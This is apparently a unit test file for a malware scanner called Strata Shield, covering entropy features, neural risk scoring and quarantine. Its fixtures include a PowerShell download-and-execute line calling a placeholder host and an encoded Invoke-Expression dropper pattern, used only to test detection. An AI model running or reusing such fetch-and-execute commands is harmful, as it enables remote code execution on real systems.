#!/usr/bin/env python3
"""Unit tests for Strata Shield features, neural scoring, and quarantine."""

from __future__ import annotations

import os
import stat
import sys
import tempfile
import unittest
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT / "src"))

from strata_shield.features import extract_features, shannon_entropy
from strata_shield.nn_model import ShieldNetwork
from strata_shield.quarantine import delete_item, list_quarantine, quarantine_file, restore_item
from strata_shield.scanner import scan_file


WEIGHTS = ROOT / "src" / "strata_shield" / "weights.json"


class FeatureTests(unittest.TestCase):
    def test_entropy_of_repeated_bytes_is_low(self) -> None:
        self.assertLess(shannon_entropy(b"aaaaaaa"), 0.1)

    def test_clean_text_features(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            path = Path(tmp) / "notes.txt"
            path.write_text("Shopping list\nMilk\nBread\n", encoding="utf-8")
            features = extract_features(path)
            self.assertEqual(features.observations["is_pe"], False)
            self.assertEqual(features.observations["double_extension"], False)
            self.assertLess(float(features.observations["entropy"]), 5.0)

    def test_double_extension_and_pe_header(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            path = Path(tmp) / "invoice.pdf.exe"
            path.write_bytes(b"MZ" + b"\x00" * 64 + b"UPX!")
            features = extract_features(path)
            self.assertTrue(features.observations["double_extension"])
            self.assertTrue(features.observations["is_pe"])
            self.assertTrue(features.observations["high_risk_extension"])

    def test_powershell_patterns(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            path = Path(tmp) / "update.ps1"
            path.write_text(
                "IEX (New-Object Net.WebClient).DownloadString('http://example.invalid/a')\n"
                "[Convert]::FromBase64String($blob)\n",
                encoding="utf-8",
            )
            features = extract_features(path)
            self.assertGreater(float(features.observations["powershell_danger"]), 0.0)


class NeuralNetworkTests(unittest.TestCase):
    @classmethod
    def setUpClass(cls) -> None:
        cls.network = ShieldNetwork.load(WEIGHTS)

    def test_clean_text_scores_low(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            path = Path(tmp) / "readme.txt"
            path.write_text("This is an ordinary note about gardening and tea.\n" * 8, encoding="utf-8")
            result = self.network.score_file(path)
            self.assertEqual(result.tier, "Clean")
            self.assertLess(result.score, 40)

    def test_clean_source_scores_low(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            path = Path(tmp) / "hello.py"
            path.write_text("def greet(name):\n    return f'hello {name}'\n", encoding="utf-8")
            result = self.network.score_file(path)
            self.assertEqual(result.tier, "Clean")
            self.assertLess(result.score, 40)

    def test_double_extension_scores_high(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            path = Path(tmp) / "report.pdf.exe"
            path.write_bytes(b"MZ" + bytes(range(256)) * 40)
            result = self.network.score_file(path)
            self.assertIn(result.tier, {"Suspicious", "High Risk"})
            self.assertGreaterEqual(result.score, 40)
            self.assertTrue(any("double extension" in reason for reason in result.reasons))

    def test_high_entropy_packed_sample_scores_high(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            path = Path(tmp) / "packed.exe"
            path.write_bytes(b"MZ" + b"UPX0" + os.urandom(8192))
            result = self.network.score_file(path)
            self.assertEqual(result.tier, "High Risk")
            self.assertGreaterEqual(result.score, 70)

    def test_suspicious_powershell_scores_high(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            path = Path(tmp) / "dropper.ps1"
            blob = "A" * 120
            path.write_text(
                "powershell -enc SQBFAFgA\n"
                "Invoke-Expression ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('"
                + blob
                + "')))\n",
                encoding="utf-8",
            )
            result = self.network.score_file(path)
            self.assertIn(result.tier, {"Suspicious", "High Risk"})
            self.assertGreaterEqual(result.score, 40)

    def test_scan_file_includes_neural_result(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            path = Path(tmp) / "plain.txt"
            path.write_text("hello\n", encoding="utf-8")
            finding = scan_file(path, self.network)
            self.assertEqual(finding.tier, "Clean")
            self.assertIsNotNone(finding.neural)


class QuarantineTests(unittest.TestCase):
    def setUp(self) -> None:
        self.tmp = tempfile.TemporaryDirectory()
        self.home = Path(self.tmp.name) / "shield-home"
        os.environ["STRATA_SHIELD_HOME"] = str(self.home)
        self.source = Path(self.tmp.name) / "bad.exe"
        self.source.write_bytes(b"MZ suspicious payload")
        self.source.chmod(0o755)

    def tearDown(self) -> None:
        os.environ.pop("STRATA_SHIELD_HOME", None)
        self.tmp.cleanup()

    def test_quarantine_makes_file_unreadable_and_stores_metadata(self) -> None:
        item = quarantine_file(self.source, score=88, tier="High Risk", reasons=["test"])
        self.assertFalse(self.source.exists())
        stored = Path(item.stored_path)
        self.assertTrue(stored.exists())
        self.assertEqual(stat.S_IMODE(stored.stat().st_mode), 0)
        listed = list_quarantine()
        self.assertEqual(len(listed), 1)
        self.assertEqual(listed[0].original_path, str(self.source.resolve()))
        self.assertEqual(listed[0].score, 88)

    def test_restore_returns_file_and_mode(self) -> None:
        item = quarantine_file(self.source, score=70, tier="High Risk", reasons=["test"])
        restored = restore_item(item.item_id)
        self.assertTrue(restored.is_file())
        self.assertEqual(restored.read_bytes(), b"MZ suspicious payload")
        self.assertEqual(stat.S_IMODE(restored.stat().st_mode), 0o755)
        self.assertEqual(list_quarantine(), [])

    def test_delete_removes_quarantine_item(self) -> None:
        item = quarantine_file(self.source, score=70, tier="High Risk", reasons=["test"])
        delete_item(item.item_id)
        self.assertEqual(list_quarantine(), [])
        self.assertFalse(Path(item.stored_path).exists())


if __name__ == "__main__":
    unittest.main()
